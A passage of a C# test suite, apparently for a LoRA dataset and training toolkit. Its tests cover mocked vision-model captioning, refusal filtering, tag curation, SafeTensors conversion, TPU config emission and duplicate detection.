        var notFoundHandler = new StatusCodeMockHandler(HttpStatusCode.NotFound, "{\"error\":\"model 'llava' not found\"}", () => Interlocked.Increment(ref callCount));
        var summary = await AutoCaptioner.CaptionDirectoryAsync(new AutoCaptionOptions
        {
            DatasetDirectory = ds,
            EndpointUrl = "http://127.0.0.1:11434",
            ModelName = "llava",
            MaxConcurrency = 1
        }, httpHandler: notFoundHandler);

        Assert(!string.IsNullOrWhiteSpace(summary.AbortedReason), "Expected AbortedReason on HTTP 404");
        Assert(callCount == 1, $"Expected fail-fast after 1 HTTP call instead of 25, got {callCount}");

        // 4. Verify ModelName="auto" resolves model dynamically via /api/tags before generating captions.
        string autoDs = Path.Combine(root, "auto_model_ds");
        Directory.CreateDirectory(autoDs);
        File.WriteAllBytes(Path.Combine(autoDs, "sample.png"), MakeFakePng(512, 512, 9));

        var autoHandler = new MockVisionHandler(req =>
        {
            if (req.RequestUri!.AbsolutePath == "/api/tags")
            {
                return """{"models":[{"name":"phi:latest"},{"name":"gemma4-nano:e2b-multimodal"}]}""";
            }
            string reqBody = req.Content!.ReadAsStringAsync().GetAwaiter().GetResult();
            Assert(reqBody.Contains("gemma4-nano:e2b-multimodal"), $"Expected auto-detected vision model in generate call, got: {reqBody}");
            return """{"response":"vibrant anime portrait, studio lighting"}""";
        });

        var autoRes = await AutoCaptioner.CaptionDirectoryAsync(new AutoCaptionOptions
        {
            DatasetDirectory = autoDs,
            EndpointUrl = "http://127.0.0.1:11434",
            ModelName = "auto",
            TriggerWord = "auto_tok"
        }, httpHandler: autoHandler);

        Assert(autoRes.ResolvedModelName == "gemma4-nano:e2b-multimodal", $"Unexpected ResolvedModelName: {autoRes.ResolvedModelName}");
        Assert(autoRes.CaptionedCount == 1, $"Expected 1 captioned image, got {autoRes.CaptionedCount}");

        // 5. Verify HTTP 500 llama.cpp OOM fails fast immediately instead of repeatedly crashing llama-server.
        int oomCalls = 0;
        var oomHandler = new StatusCodeMockHandler(
            HttpStatusCode.InternalServerError,
            "{\"error\":\"runtime OOM detected; failed to allocate buffer\"}",
            () => Interlocked.Increment(ref oomCalls));
        var oomSummary = await AutoCaptioner.CaptionDirectoryAsync(new AutoCaptionOptions
        {
            DatasetDirectory = ds,
            EndpointUrl = "http://127.0.0.1:11434",
            ModelName = "qwen3.5:2b",
            MaxConcurrency = 1
        }, httpHandler: oomHandler);

        Assert(!string.IsNullOrWhiteSpace(oomSummary.AbortedReason) && oomSummary.AbortedReason.Contains("out of memory"),
            $"Expected OOM abort reason, got: {oomSummary.AbortedReason}");
        Assert(oomCalls == 1, $"Expected fail-fast after 1 OOM call, got {oomCalls}");
    }

    private static async Task TestAutoCaptionerRefusalStylesAndSyncAsync(string root)
    {
        // 1. Verify bulleted LLaVA prose + preamble + Note cleanup in BooruTags mode.
        string rawBullets = "Sure, here are the tags:\n- anime style\n- dramatic lighting\n1. blue eyes.\n2) neon city\nNote: let me know if you need more.";
        string normTags = AutoCaptioner.NormalizeCaption(rawBullets, "my_trig", CaptionStyle.BooruTags, maxTagCount: 40);
        Assert(normTags == "my_trig, anime style, dramatic lighting, blue eyes, neon city", $"Bullet normalization mismatch: '{normTags}'");

        // 2. Verify NaturalLanguage (FLUX) mode preserves sentences cleanly.
        string rawProse = "The image shows a knight standing under rain-soaked neon signs. Soft cyan rim light catches the wet armor.";
        string normProse = AutoCaptioner.NormalizeCaption(rawProse, "my_trig", CaptionStyle.NaturalLanguage);
        Assert(normProse == "my_trig, a knight standing under rain-soaked neon signs. Soft cyan rim light catches the wet armor.",
            $"Natural language normalization mismatch: '{normProse}'");

        // 3. Verify refusal detection rejects poisoning .txt while valid images write & sync metadata.jsonl.
        string ds = Path.Combine(root, "refusal_sync_ds");
        Directory.CreateDirectory(ds);
        File.WriteAllBytes(Path.Combine(ds, "01_ok.png"), MakeFakePng(512, 512, 11));
        File.WriteAllBytes(Path.Combine(ds, "02_refused.png"), MakeFakePng(512, 512, 12));
        File.WriteAllText(Path.Combine(ds, "metadata.jsonl"),
            "{\"file_name\":\"01_ok.png\",\"text\":\"placeholder\"}\n{\"file_name\":\"02_refused.png\",\"text\":\"placeholder\"}\n");

        int idx = 0;
        var mixedHandler = new MockVisionHandler(_ =>
        {
            int cur = Interlocked.Increment(ref idx);
            return cur == 1
                ? """{"response":"- crisp ink lines\n- cel shading"}"""
                : """{"response":"I'm sorry, I cannot describe this image because it violates my usage policies."}""";
        });

        var summary = await AutoCaptioner.CaptionDirectoryAsync(new AutoCaptionOptions
        {
            DatasetDirectory = ds,
            EndpointUrl = "http://127.0.0.1:11434",
            ModelName = "llava:latest",
            TriggerWord = "my_trig",
            MaxConcurrency = 1,
            RejectRefusals = true,
            SyncMetadataJsonl = true
        }, httpHandler: mixedHandler);

        Assert(summary.CaptionedCount == 1, $"Expected 1 captioned, got {summary.CaptionedCount}");
        Assert(summary.RefusedCount == 1, $"Expected 1 refused, got {summary.RefusedCount}");
        Assert(summary.FailedCount == 0, $"Expected 0 failed, got {summary.FailedCount}");
        Assert(summary.MetadataJsonlSynced, "Expected metadata.jsonl to be synced");
        Assert(File.Exists(Path.Combine(ds, "01_ok.txt")), "Expected 01_ok.txt written");
        Assert(!File.Exists(Path.Combine(ds, "02_refused.txt")), "Refused caption must NOT be written to 02_refused.txt");

        string jsonl = File.ReadAllText(Path.Combine(ds, "metadata.jsonl"));
        Assert(jsonl.Contains("my_trig, crisp ink lines, cel shading"), $"metadata.jsonl did not sync: {jsonl}");

        // 4. Verify non-destructive TestSingleImageAsync does NOT write a .txt file.
        string singleImg = Path.Combine(root, "preview_only.png");
        File.WriteAllBytes(singleImg, MakeFakePng(512, 512, 99));
        var singleHandler = new MockVisionHandler(_ => """{"response":"Tags: dramatic spotlight, painterly brushwork"}""");
        var testRes = await AutoCaptioner.TestSingleImageAsync(singleImg, new AutoCaptionOptions
        {
            DatasetDirectory = root,
            EndpointUrl = "http://127.0.0.1:11434",
            ModelName = "llava:latest",
            TriggerWord = "my_trig"
        }, httpHandler: singleHandler);

        Assert(!testRes.WasRefusal, "Expected non-refusal single test");
        Assert(testRes.NormalizedCaption == "my_trig, dramatic spotlight, painterly brushwork", $"Single test mismatch: {testRes.NormalizedCaption}");
        Assert(!File.Exists(Path.ChangeExtension(singleImg, ".txt")), "TestSingleImageAsync must be non-destructive");
    }

    private static void TestSafeTensorsPeftWarning(string root)
    {
        string path = Path.Combine(root, "raw_peft.safetensors");
        string headerJson = """{"__metadata__":{"ss_network_dim":"16","ss_network_alpha":"8"},"base_model.model.down_blocks.0.attentions.0.transformer_blocks.0.attn1.to_q.lora_A.weight":{"dtype":"F16","shape":[16,320],"data_offsets":[0,10240]}}""";
        WriteMockSafeTensors(path, headerJson, 10240);

        var info = SafeTensorsInspector.Inspect(path);
        Assert(info.CompatibilityWarnings.Any(w => w.Contains("base_model.model")), "Expected PEFT base_model.model warning");
        Assert(info.CompatibilityWarnings.Any(w => w.Contains(".alpha")), "Expected missing .alpha warning");
    }

    private static void TestTpuMultiChipAndExportKeys()
    {
        Assert(TrainingConfigEmitter.ResolveTpuChipCount("v6e-4") == 4, "Expected 4 chips for v6e-4");
        Assert(TrainingConfigEmitter.ResolveTpuChipCount("v5litepod-8") == 8, "Expected 8 chips for v5litepod-8");
        Assert(TrainingConfigEmitter.ResolveTpuChipCount("v5litepod-1") == 1, "Expected 1 chip for v5litepod-1");

        var profile = TrainingConfigEmitter.CreateDefaultProfile(BaseModelArch.Sdxl, ComputeTarget.CloudTpuXla, "mc_xl", "xl_tok") with
        {
            TpuAcceleratorType = "v6e-4",
            BatchSize = 2,
            GradientAccumulation = 2,
            ImageCount = 160,
            Repeats = 1,
            Epochs = 4
        };
        var plan = TrainingConfigEmitter.BuildPlan(profile);
        Assert(plan.EffectiveBatchSize == 16, $"Expected eff batch 16 (2*2*4 chips), got {plan.EffectiveBatchSize}");
        Assert(plan.StepsPerEpoch == 10, $"Expected 10 steps/epoch, got {plan.StepsPerEpoch}");
        Assert(plan.TotalSteps == 40, $"Expected 40 total steps, got {plan.TotalSteps}");

        string py = plan.EmittedFiles["train_lora_tpu.py"];
        Assert(py.Contains("xmp.spawn(train_worker"), "Expected multi-chip xmp.spawn entrypoint");
        Assert(py.Contains("MpDeviceLoader"), "Expected MpDeviceLoader for multi-chip TPU");
        Assert(py.Contains("export_haven_lora_safetensors"), "Expected Haven-native SafeTensors converter");
        Assert(py.Contains(".lora_down.weight") && py.Contains(".alpha"), "Expected Haven/sd.cpp native tensor keys");
    }

    private static void TestCaptionCurator(string root)
    {
        string dir = Path.Combine(root, "tags_ds");
        Directory.CreateDirectory(dir);

        File.WriteAllText(Path.Combine(dir, "000001_a.txt"), "dark_armor, watermark, studio lighting, dark_armor, signature");
        File.WriteAllText(Path.Combine(dir, "000002_b.txt"), "cyber_style, 1girl, watermark, dramatic glow");
        File.WriteAllText(Path.Combine(dir, "metadata.jsonl"),
            "{\"file_name\":\"000001_a.png\",\"text\":\"old\"}\n{\"file_name\":\"000002_b.png\",\"text\":\"old2\"}\n");

        var analytics = CaptionCurator.Analyze(dir);
        Assert(analytics.CaptionFileCount == 2, $"Expected 2 caption files, got {analytics.CaptionFileCount}");
        Assert(analytics.DetectedNoiseTags.Any(t => t.Tag == "watermark" && t.Count == 2), "Expected watermark noise tag detected");
        Assert(analytics.DetectedNoiseTags.Any(t => t.Tag == "signature" && t.Count == 1), "Expected signature noise tag detected");

        var summary = CaptionCurator.ApplyMutations(new TagMutationOptions
        {
            RootDirectory = dir,
            EnsureTriggerPrefix = "cyber_style",
            StripTags = ["watermark", "signature"],
            ReplaceTags = new Dictionary<string, string> { ["1girl"] = "heroine" },
            DeduplicateTags = true,
            ReplaceUnderscoresWithSpaces = true,
            SyncMetadataJsonl = true
        });

        Assert(summary.FilesModified == 2, $"Expected 2 modified files, got {summary.FilesModified}");
        Assert(summary.TriggersPrepended == 1, $"Expected 1 trigger prepended, got {summary.TriggersPrepended}");
        Assert(summary.TagsReplaced == 1, $"Expected 1 tag replaced, got {summary.TagsReplaced}");
        Assert(summary.MetadataJsonlSynced, "Expected metadata.jsonl to be synchronized");

        string cap1 = File.ReadAllText(Path.Combine(dir, "000001_a.txt"));
        string cap2 = File.ReadAllText(Path.Combine(dir, "000002_b.txt"));
        Assert(cap1 == "cyber_style, dark armor, studio lighting", $"Unexpected cap1: '{cap1}'");
        Assert(cap2 == "cyber_style, heroine, dramatic glow", $"Unexpected cap2: '{cap2}'");

        string jsonl = File.ReadAllText(Path.Combine(dir, "metadata.jsonl"));
        Assert(jsonl.Contains("cyber_style, dark armor, studio lighting"), "metadata.jsonl did not sync cap1");
    }

    private static void TestProjectProfileStore(string root)
    {
        string path = Path.Combine(root, "demo.loraforge.json");
        var orig = new LoraForgeProjectFile
        {
            DatasetDirectory = "/data/raw",
            StagedOutputDirectory = "/data/staged",
            HavenServerUrl = "http://127.0.0.1:1234",
            Training = TrainingConfigEmitter.CreateDefaultProfile(BaseModelArch.Flux1, ComputeTarget.CloudTpuXla, "flux_proj", "flux_tok") with
            {
                TpuAcceleratorType = "v6e-4",
                UseSpotTpu = true
            }
        };

        ProjectProfileStore.Save(path, orig);
        var loaded = ProjectProfileStore.Load(path);
        Assert(loaded.DatasetDirectory == "/data/raw", "DatasetDirectory mismatch");
        Assert(loaded.Training.Architecture == BaseModelArch.Flux1, "Architecture mismatch");
        Assert(loaded.Training.Backend == ComputeTarget.CloudTpuXla, "Backend mismatch");
        Assert(loaded.Training.TpuAcceleratorType == "v6e-4", "TPU type mismatch");
    }

    private static async Task TestHavenBridgeAsync()
    {
        var telemetryHandler = new MockVisionHandler(req =>
        {
            Assert(req.RequestUri!.AbsolutePath == "/api/telemetry", $"Unexpected telemetry path: {req.RequestUri}");
            return """{"ok":true,"active_model":"RealVisXL.safetensors","active_arch":"sdxl","loras":[{"name":"my_lora_v1","base_arch":"sdxl","recommended_weight":0.85,"triggers":["my_tok"]},{"name":"live_haven_lora","base_arch":"","arch":"sd15","compatible":false,"recommended_weight":0.8,"triggers":["concept_style"]}]}""";
        });

        var snap = await HavenBridgeClient.ProbeTelemetryAsync("http://127.0.0.1:1234", httpHandler: telemetryHandler);
        Assert(snap.IsReachable, "Expected reachable telemetry snapshot");
        Assert(snap.ActiveModel == "RealVisXL.safetensors", "ActiveModel mismatch");
        Assert(snap.DiscoveredLoras.Count == 2, $"Expected 2 discovered LoRAs, got {snap.DiscoveredLoras.Count}");
        Assert(snap.DiscoveredLoras[0].Name == "my_lora_v1" && snap.DiscoveredLoras[0].BaseArch == "sdxl" && snap.DiscoveredLoras[0].Compatible is null, "Legacy base_arch LoRA mismatch");
        Assert(snap.DiscoveredLoras[1].Name == "live_haven_lora" && snap.DiscoveredLoras[1].BaseArch == "sd15" && snap.DiscoveredLoras[1].Compatible == false, "Live Haven arch/compatible parsing mismatch");

        byte[] expectedPng = MakeFakePng(64, 64, 7);
        string b64 = Convert.ToBase64String(expectedPng);
        var renderHandler = new MockVisionHandler(req =>
        {
            Assert(req.RequestUri!.AbsolutePath == "/v1/images/generations", $"Unexpected render path: {req.RequestUri}");
            return $$"""{"data":[{"b64_json":"{{b64}}"}]}""";
        });

        byte[] got = await HavenBridgeClient.SmokeTestRenderAsync("http://127.0.0.1:1234", "test prompt", "my_lora_v1", 0.85, httpHandler: renderHandler);
        Assert(got.SequenceEqual(expectedPng), "Smoke-test PNG bytes mismatch");
    }

    private static void TestSafeTensorsConverter(string root)
    {
        string inPath = Path.Combine(root, "raw_peft_in.safetensors");
        string outPath = Path.Combine(root, "converted_haven.safetensors");

        string headerJson = """
            {
              "__metadata__": {"ss_network_dim": "16"},
              "base_model.model.down_blocks.0.attentions.0.transformer_blocks.0.attn2.to_k.lora_A.default.weight": {"dtype":"F16","shape":[16,2048],"data_offsets":[0,64]},
              "base_model.model.down_blocks.0.attentions.0.transformer_blocks.0.attn2.to_k.lora_B.default.weight": {"dtype":"F16","shape":[640,16],"data_offsets":[64,128]}
            }
            """;
        byte[] hdrBytes = Encoding.UTF8.GetBytes(headerJson);
        byte[] lenPrefix = new byte[8];
        BinaryPrimitives.WriteUInt64LittleEndian(lenPrefix, (ulong)hdrBytes.Length);

        byte[] payloadA = Enumerable.Range(0, 64).Select(i => (byte)(i + 1)).ToArray();
        byte[] payloadB = Enumerable.Range(0, 64).Select(i => (byte)(200 - i)).ToArray();
        using (var fs = File.Create(inPath))
        {
            fs.Write(lenPrefix);
            fs.Write(hdrBytes);
            fs.Write(payloadA);
            fs.Write(payloadB);
        }

        var summary = SafeTensorsConverter.ConvertToHaven(new SafeTensorsConversionOptions
        {
            InputPath = inPath,
            OutputPath = outPath,
            OverrideAlpha = 12.0,
            TriggerWord = "haven_tok",
            WriteHavenSidecar = true
        });

        Assert(summary.TargetArchitecture == "sdxl", $"Expected auto-detected sdxl, got {summary.TargetArchitecture}");
        Assert(summary.RenamedTensors == 2, $"Expected 2 renamed tensors, got {summary.RenamedTensors}");
        Assert(summary.InjectedAlphaScalars == 1, $"Expected 1 injected alpha scalar, got {summary.InjectedAlphaScalars}");
        Assert(summary.TotalOutputTensors == 3, $"Expected 3 total output tensors, got {summary.TotalOutputTensors}");
        Assert(!string.IsNullOrEmpty(summary.SidecarPath) && File.Exists(summary.SidecarPath), "Missing Haven sidecar");

        // Re-inspect converted file: should have 0 compatibility warnings!
        var inspected = SafeTensorsInspector.Inspect(outPath);
        Assert(inspected.CompatibilityWarnings.Count == 0,
            $"Converted file still had warnings: {string.Join("; ", inspected.CompatibilityWarnings)}");
        Assert(inspected.DetectedArchitecture == "sdxl", "Converted arch mismatch");
        Assert(inspected.NetworkAlpha == 12.0, $"Converted alpha mismatch: {inspected.NetworkAlpha}");
        Assert(inspected.Triggers.Contains("haven_tok"), "Converted trigger missing");

        // Verify exact binary integrity of preserved tensor payloads + injected F32 alpha scalar!
        using var outFs = File.OpenRead(outPath);
        Span<byte> outLenBuf = stackalloc byte[8];
        outFs.ReadExactly(outLenBuf);
        ulong outHdrLen = BinaryPrimitives.ReadUInt64LittleEndian(outLenBuf);
        Assert(outHdrLen % 8 == 0, "Output SafeTensors header should be 8-byte aligned");

        byte[] outHdrBytes = new byte[outHdrLen];
        outFs.ReadExactly(outHdrBytes);
        using var outDoc = JsonDocument.Parse(outHdrBytes);

        string downKey = "unet.down_blocks.0.attentions.0.transformer_blocks.0.attn2.to_k.lora_down.weight";
        string upKey = "unet.down_blocks.0.attentions.0.transformer_blocks.0.attn2.to_k.lora_up.weight";
        string alphaKey = "unet.down_blocks.0.attentions.0.transformer_blocks.0.attn2.to_k.alpha";
        Assert(outDoc.RootElement.TryGetProperty(downKey, out var downEl), "Missing renamed lora_down key");
        Assert(outDoc.RootElement.TryGetProperty(upKey, out var upEl), "Missing renamed lora_up key");
        Assert(outDoc.RootElement.TryGetProperty(alphaKey, out var alphaEl), "Missing injected .alpha key");

        long dataBase = 8L + (long)outHdrLen;
        byte[] gotA = new byte[64];
        outFs.Position = dataBase + downEl.GetProperty("data_offsets")[0].GetInt64();
        outFs.ReadExactly(gotA);
        Assert(gotA.SequenceEqual(payloadA), "lora_down payload bytes corrupted during streaming conversion");

        byte[] gotB = new byte[64];
        outFs.Position = dataBase + upEl.GetProperty("data_offsets")[0].GetInt64();
        outFs.ReadExactly(gotB);
        Assert(gotB.SequenceEqual(payloadB), "lora_up payload bytes corrupted during streaming conversion");

        Span<byte> gotAlpha = stackalloc byte[4];
        outFs.Position = dataBase + alphaEl.GetProperty("data_offsets")[0].GetInt64();
        outFs.ReadExactly(gotAlpha);
        float alphaVal = BinaryPrimitives.ReadSingleLittleEndian(gotAlpha);
        Assert(Math.Abs(alphaVal - 12.0f) < 0.0001f, $"Injected alpha float mismatch: {alphaVal}");
    }

    private static void TestPerceptualNearDuplicates(string root)
    {
        string ds = Path.Combine(root, "dhash_ds");
        Directory.CreateDirectory(ds);

        // Create two visually identical gradient BMPs at different resolutions (different SHA-256!) + one inverted image.
        WriteGradientBmp(Path.Combine(ds, "a_lowres_copy.bmp"), 400, 400, invert: false);
        WriteGradientBmp(Path.Combine(ds, "z_highres_master.bmp"), 800, 800, invert: false);
        WriteGradientBmp(Path.Combine(ds, "m_different_scene.bmp"), 600, 600, invert: true);

        var report = DatasetScanner.Scan(ds, new DatasetScanOptions
        {
            TargetResolution = 512,
            MinShortSide = 384,
            ComputeContentHashes = true,
            ComputePerceptualHashes = true,
            MaxNearDuplicateDistance = 4
        });

        Assert(report.DuplicateCount == 0, $"Expected 0 exact SHA-256 duplicates, got {report.DuplicateCount}");
        Assert(report.NearDuplicateCount == 1, $"Expected 1 perceptual near-duplicate, got {report.NearDuplicateCount}");
        Assert(report.CuratedCleanCount == 2, $"Expected 2 clean images, got {report.CuratedCleanCount}");

        var lowResCopy = report.Entries.Single(e => e.RelativePath == "a_lowres_copy.bmp");
        var highResMaster = report.Entries.Single(e => e.RelativePath == "z_highres_master.bmp");
        Assert(highResMaster.IsCleanCuratedCandidate, "Higher-res master must remain clean primary");
        Assert(lowResCopy.Flags.HasFlag(ExclusionFlags.NearDuplicate), "Lower-res copy must be flagged NearDuplicate");
        Assert(lowResCopy.NearDuplicateOf == "z_highres_master.bmp", $"Unexpected NearDuplicateOf: {lowResCopy.NearDuplicateOf}");
    }

    private static void TestPersistentIndexCache(string root)
    {
        string ds = Path.Combine(root, "indexed_ds");
        Directory.CreateDirectory(ds);

        File.WriteAllBytes(Path.Combine(ds, "01_master.png"), MakeFakePng(512, 512, 41));
        File.WriteAllBytes(Path.Combine(ds, "02_exact_dup.png"), MakeFakePng(512, 512, 41));
        WriteGradientBmp(Path.Combine(ds, "03_near_low.bmp"), 400, 400, invert: false);
        WriteGradientBmp(Path.Combine(ds, "04_near_high.bmp"), 800, 800, invert: false);

        var scanOpts = new DatasetScanOptions
        {
            TargetResolution = 512,
            MinShortSide = 384,
            ComputeContentHashes = true,
            ComputePerceptualHashes = true,
            UsePersistentIndex = true
        };

        var r1 = DatasetScanner.Scan(ds, scanOpts);
        Assert(r1.IndexCacheMisses == 4 && r1.IndexCacheHits == 0,
            $"Expected 0 hits / 4 misses on initial scan, got {r1.IndexCacheHits}/{r1.IndexCacheMisses}");
        Assert(!string.IsNullOrEmpty(r1.IndexFilePath) && File.Exists(r1.IndexFilePath), "Expected .loraforge-index.json written");
        Assert(r1.DuplicateCount == 1 && r1.NearDuplicateCount == 1, $"Unexpected dupe counts: {r1.DuplicateCount}/{r1.NearDuplicateCount}");

        var dupEntry = r1.Entries.Single(e => e.RelativePath == "02_exact_dup.png");
        Assert(dupEntry.DuplicateOf == "01_master.png", $"Expected DuplicateOf=01_master.png, got '{dupEntry.DuplicateOf}'");

        // Second scan: must hit 4/4 from index, ignore .loraforge-index.json itself, and preserve duplicate groups.
        var r2 = DatasetScanner.Scan(ds, scanOpts);
        Assert(r2.TotalFiles == 4, $"Expected .loraforge-index.json to be excluded from TotalFiles, got {r2.TotalFiles}");
        Assert(r2.IndexCacheHits == 4 && r2.IndexCacheMisses == 0,
            $"Expected 4 hits / 0 misses on warm re-scan, got {r2.IndexCacheHits}/{r2.IndexCacheMisses}");
        Assert(r2.DuplicateCount == 1 && r2.NearDuplicateCount == 1, "Expected duplicates preserved from cached index");

        // Verify custom perceptual provider also avoids re-hashing unchanged files once cached.
        string customDs = Path.Combine(root, "indexed_custom_ds");
        Directory.CreateDirectory(customDs);
        WriteGradientBmp(Path.Combine(customDs, "a.bmp"), 400, 400, invert: false);
        WriteGradientBmp(Path.Combine(customDs, "b.bmp"), 800, 800, invert: false);
        int customCalls = 0;
        ulong? CountingProvider(string p)
        {
            Interlocked.Increment(ref customCalls);
            return PerceptualHasher.TryComputeDHash64(p);
        }
        var c1 = DatasetScanner.Scan(customDs, scanOpts, perceptualHashProvider: CountingProvider);
        Assert(customCalls == 2 && c1.IndexCacheMisses == 2, $"Expected 2 initial custom hash calls, got {customCalls}");
        var c2 = DatasetScanner.Scan(customDs, scanOpts, perceptualHashProvider: CountingProvider);
        Assert(customCalls == 2 && c2.IndexCacheHits == 2 && c2.IndexCacheMisses == 0,
            $"Expected 0 extra hash calls on cached re-scan, got calls={customCalls}, hits={c2.IndexCacheHits}");

        // Dynamic threshold evaluation must still recompute LowResCount from cached dimensions.
        var rStrict = DatasetScanner.Scan(ds, scanOpts with { MinShortSide = 450 });
        Assert(rStrict.IndexCacheHits == 4 && rStrict.LowResCount == 1,
            $"Expected 4 cache hits and dynamic LowResCount=1, got hits={rStrict.IndexCacheHits}, lowRes={rStrict.LowResCount}");

        // Adding 1 new file only hashes that 1 new file.
        File.WriteAllBytes(Path.Combine(ds, "05_brand_new.png"), MakeFakePng(600, 600, 77));
        var r3 = DatasetScanner.Scan(ds, scanOpts);
        Assert(r3.IndexCacheHits == 4 && r3.IndexCacheMisses == 1,
            $"Expected 4 cached hits / 1 new miss, got {r3.IndexCacheHits}/{r3.IndexCacheMisses}");

        // Verify .loraforge-index.json persists grouped duplicate records.
        var (doc, exists) = DatasetIndexStore.TryLoad(ds);
        Assert(exists && doc.Entries.Count == 5 && doc.DuplicateGroups.Count == 2,
            $"Expected 5 indexed entries and 2 duplicate groups, got entries={doc.Entries.Count}, groups={doc.DuplicateGroups.Count}");
    }

    private static async Task TestAutoCaptionerSkipsDuplicatesAsync(string root)
    {
        string ds = Path.Combine(root, "autocap_dedupe_ds");
        Directory.CreateDirectory(ds);

        File.WriteAllBytes(Path.Combine(ds, "a_primary.png"), MakeFakePng(512, 512, 55));
        File.WriteAllBytes(Path.Combine(ds, "b_exact_clone.png"), MakeFakePng(512, 512, 55));
        WriteGradientBmp(Path.Combine(ds, "c_near_lowres.bmp"), 400, 400, invert: false);
        WriteGradientBmp(Path.Combine(ds, "d_near_master.bmp"), 800, 800, invert: false);

        int visionCalls = 0;
        var handler = new MockVisionHandler(_ =>
        {
            Interlocked.Increment(ref visionCalls);
            return """{"response":"clean studio shot, dramatic rim light"}""";
        });

        // Pre-warm index once, then run AutoCaptioner with both SkipDuplicates & SkipNearDuplicates enabled.
        DatasetScanner.Scan(ds, new DatasetScanOptions
        {
            ComputeContentHashes = true,
            ComputePerceptualHashes = true,
            UsePersistentIndex = true
        });

        var summary = await AutoCaptioner.CaptionDirectoryAsync(new AutoCaptionOptions
        {
            DatasetDirectory = ds,
            EndpointUrl = "http://127.0.0.1:11434",
            ModelName = "llava:latest",
            TriggerWord = "dedupe_tok",
            SkipDuplicates = true,
            SkipNearDuplicates = true,
            UsePersistentIndex = true
        }, httpHandler: handler);

        Assert(visionCalls == 2, $"Expected only 2 VLM calls (2 masters), got {visionCalls}");
        Assert(summary.TotalImages == 2, $"Expected 2 unique targets, got {summary.TotalImages}");
        Assert(summary.CaptionedCount == 2, $"Expected 2 captioned, got {summary.CaptionedCount}");
        Assert(summary.SkippedDuplicateCount == 2, $"Expected 2 skipped duplicates (1 exact + 1 near), got {summary.SkippedDuplicateCount}");
        Assert(summary.IndexCacheHits == 4, $"Expected 4 warm index cache hits during AutoCaption scan, got {summary.IndexCacheHits}");

        Assert(File.Exists(Path.Combine(ds, "a_primary.txt")), "Expected caption for exact primary");
        Assert(!File.Exists(Path.Combine(ds, "b_exact_clone.txt")), "Must NOT write caption for exact duplicate clone");
        Assert(File.Exists(Path.Combine(ds, "d_near_master.txt")), "Expected caption for higher-res near-dupe master");
        Assert(!File.Exists(Path.Combine(ds, "c_near_lowres.txt")), "Must NOT write caption for lower-res near-duplicate");

        // Verify opt-out (--include-dupes) still captions all images if explicitly requested.
        int optOutCalls = 0;
        var optOutHandler = new MockVisionHandler(_ =>
        {
            Interlocked.Increment(ref optOutCalls);
            return """{"response":"portrait shot"}""";
        });

        var optOutSummary = await AutoCaptioner.CaptionDirectoryAsync(new AutoCaptionOptions
        {
            DatasetDirectory = ds,
            EndpointUrl = "http://127.0.0.1:11434",
            ModelName = "llava:latest",
            SkipDuplicates = false,
            SkipNearDuplicates = false
        }, httpHandler: optOutHandler);

        Assert(optOutCalls == 2 && optOutSummary.SkippedDuplicateCount == 0 && optOutSummary.SkippedExistingCount == 2,
            $"Opt-out expected 2 new calls + 2 existing + 0 dupe skips, got calls={optOutCalls}, dupes={optOutSummary.SkippedDuplicateCount}, existing={optOutSummary.SkippedExistingCount}");
    }

    private static void TestWd14TaggerHelpers(string root)
    {
        // 1. Model shorthand resolution.
        Assert(Wd14Tagger.ResolveModelId("swinv2") == "SmilingWolf/wd-swinv2-tagger-v3", "swinv2 alias mismatch");
        Assert(Wd14Tagger.ResolveModelId("vit") == "SmilingWolf/wd-vit-tagger-v3", "vit alias mismatch");
        Assert(Wd14Tagger.ResolveModelId("convnext") == "SmilingWolf/wd-convnext-tagger-v3", "convnext alias mismatch");
        Assert(Wd14Tagger.ResolveModelId("eva02") == "SmilingWolf/wd-eva02-large-tagger-v3", "eva02 alias mismatch");
        Assert(Wd14Tagger.ResolveModelId("custom/my-wd-tagger") == "custom/my-wd-tagger", "Custom repo passthrough mismatch");

        // 2. Danbooru tag formatting preserves kaomoji underscores while spacing normal tags.
        Assert(Wd14Tagger.FormatDanbooruTag("long_hair") == "long hair", "Expected underscores replaced with spaces");
        Assert(Wd14Tagger.FormatDanbooruTag("full_body") == "full body", "Expected full_body -> full body");
        Assert(Wd14Tagger.FormatDanbooruTag("^_^") == "^_^", "Kaomoji ^_^ must keep underscore");
        Assert(Wd14Tagger.FormatDanbooruTag("o_o") == "o_o", "Kaomoji o_o must keep underscore");

        // 3. Single-image worker JSON protocol parser.
        string fakeStdout = """
            loading model...
            {"caption":"my_tok, 1girl, solo, full body, standing, long hair","rating":"general (0.94)","characters":[{"tag":"frieren","score":0.89}],"general_tags":[{"tag":"1girl","score":0.99},{"tag":"full body","score":0.87}],"elapsed_ms":312,"provider":"CPUExecutionProvider"}
            """;
        var parsed = Wd14Tagger.ParseSingleTestJson(fakeStdout, "sample.png", "SmilingWolf/wd-swinv2-tagger-v3");
        Assert(!parsed.WasRefusal, "WD14 should never flag refusal");
        Assert(parsed.ElapsedMilliseconds == 312, $"Unexpected elapsed_ms: {parsed.ElapsedMilliseconds}");
        Assert(parsed.NormalizedCaption == "my_tok, 1girl, solo, full body, standing, long hair", $"Caption mismatch: {parsed.NormalizedCaption}");
        Assert(parsed.RawOutput.Contains("frieren (0.89)") && parsed.RawOutput.Contains("full body (0.87)"),
            $"Expected raw breakdown with scores, got: {parsed.RawOutput}");

        // 4. Worker script emission + project profile roundtrip with WD14 engine settings.
        string py = Wd14Tagger.EmitWorkerScript();
        Assert(py.Contains("Image.alpha_composite") && py.Contains("ORT_ENABLE_ALL") && py.Contains("selected_tags.csv"),
            "WD14 worker script missing alpha compositing or ONNX session setup");

        string profPath = Path.Combine(root, "wd14.loraforge.json");
        var proj = new LoraForgeProjectFile
        {
            DatasetDirectory = root,
            AutoCaption = new AutoCaptionOptions
            {
                DatasetDirectory = root,
                Engine = CaptionEngine.Wd14Onnx,
                Wd14ModelId = "SmilingWolf/wd-vit-tagger-v3",
                Wd14Threshold = 0.30,
                Wd14CharacterThreshold = 0.80,
                Wd14IncludeRating = true,
                Wd14ExcludeTags = "watermark, signature",
                MaxTagCount = 50
            }
        };
        ProjectProfileStore.Save(profPath, proj);
        var loaded = ProjectProfileStore.Load(profPath);
        Assert(loaded.AutoCaption.Engine == CaptionEngine.Wd14Onnx, "Project Engine roundtrip failed");
        Assert(loaded.AutoCaption.Wd14ModelId == "SmilingWolf/wd-vit-tagger-v3", "Project Wd14ModelId roundtrip failed");
        Assert(Math.Abs(loaded.AutoCaption.Wd14Threshold - 0.30) < 0.0001 && loaded.AutoCaption.Wd14IncludeRating,
            "Project WD14 threshold/rating roundtrip failed");
    }

    private static async Task TestVideoDatasetEngineAsync(string root)
    {
